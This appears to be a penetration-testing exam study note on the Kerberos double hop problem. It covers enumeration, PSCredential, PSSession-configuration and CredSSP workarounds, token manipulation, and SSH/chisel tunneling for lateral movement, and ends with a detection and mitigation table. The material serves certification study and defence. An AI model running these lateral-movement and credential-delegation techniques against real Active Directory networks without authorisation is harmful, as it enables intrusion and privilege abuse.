```markdown
---
tags:
  - cpts
  - penetration-testing
  - kerberos-double-hop-problem
date: "2023-10-15"
status: complete
difficulty: advanced
---

# Kerberos "Double Hop" Problem

> **🎯 Objective:** Understand and overcome the Kerberos double hop problem in Active Directory environments.

---

## 📋 Overview

The Kerberos "Double Hop" Problem is a critical authentication limitation that occurs when attempting to use Kerberos authentication across two or more network hops. This issue frequently arises during lateral movement operations, particularly with WinRM/PowerShell remoting, and can significantly impact penetration testing and red team operations.

**Key Concepts:**
- Kerberos vs. NTLM Authentication
- Ticket-based authentication mechanics
- Delegation configurations

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p 5985,3389 <target-ip>
```

### Service-Specific Enumeration
```bash
crackmapexec smb <target-ip> -u <user> -p <pass> --shares
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unconstrained Delegation Enabled | High | Critical |
| Constrained Delegation Misconfigured | Medium | High |
| CredSSP Not Disabled | Low | Medium |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: PSCredential Object Method
```bash
# From Linux attack host
evil-winrm -i <target-ip> -u <user> -p <pass>

# Create PSCredential object
$SecPassword = ConvertTo-SecureString '<password>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<domain>\<user>', $SecPassword)

# Execute commands with credentials
get-domainuser -spn -credential $Cred | select samaccountname
```

### Attack Vector 2: Register PSSession Configuration Method
```powershell
# From Windows PowerShell console
Enter-PSSession -ComputerName <target-ip> -Credential <domain>\<user>

Register-PSSessionConfiguration -Name backupadmsess -RunAsCredential <domain>\<user>
Restart-Service WinRM

Enter-PSSession -ComputerName <target-ip> -Credential <domain>\<user> -ConfigurationName backupadmsess
```

### Attack Vector 3: CredSSP Method
```powershell
# Enable CredSSP on client and server
Enable-WSManCredSSP -Role Client -DelegateComputer "<target-ip>"
Enable-WSManCredSSP -Role Server

Enter-PSSession -ComputerName <target-ip> -Credential $cred -Authentication CredSSP
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
Invoke-TokenManipulation -CreateProcess "cmd.exe" -Username "<target-user>"
```

### Persistence & Lateral Movement
```bash
# SSH tunneling for RDP and LDAP
ssh -L 3389:<target-dc>:3389 user@jump-host
ssh -L 389:<target-dc>:389 user@jump-host

# Chisel/SocksOverRDP
./chisel server -p 8080 --reverse
./chisel client target-ip:8080 R:1080:socks
```

---

## 🗺️ Exam Mental Model

```text
Kerberos Double Hop Problem -> Kerberos vs. NTLM -> Ticket Mechanics -> Delegation Configurations -> Workaround Methods (PSCredential, PSSessionConfig, CredSSP)
```

> [!SUCCESS] Rule of Thumb for Kerberos "Double Hop" Problem
> Always verify delegation configurations and use appropriate workarounds to overcome double hop limitations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| PSCredential Object Method | PowerShell Script Block Logging | Disable unconstrained delegation |
| Register PSSession Configuration | Monitor PSSession configuration changes | Use constrained delegation |
| CredSSP Usage | Enable detailed logging for CredSSP | Restrict use of CredSSP |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Kerberos double hop problem occurs due to lack of proper ticket forwarding.
> 2. Use PSCredential object method or register PSSession configuration for persistent sessions.
> 3. Monitor and log PowerShell activities to detect unauthorized use.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[WinRM Exploitation]]
- [[Credential Management]]

---

## 🧪 Practice

- [ ] HTB Room: Kerberos Double Hop
- [ ] CTF Challenge: Lateral Movement
```

This formatted content adheres to the provided template structure and includes all necessary sections, commands, and technical details from the raw notes.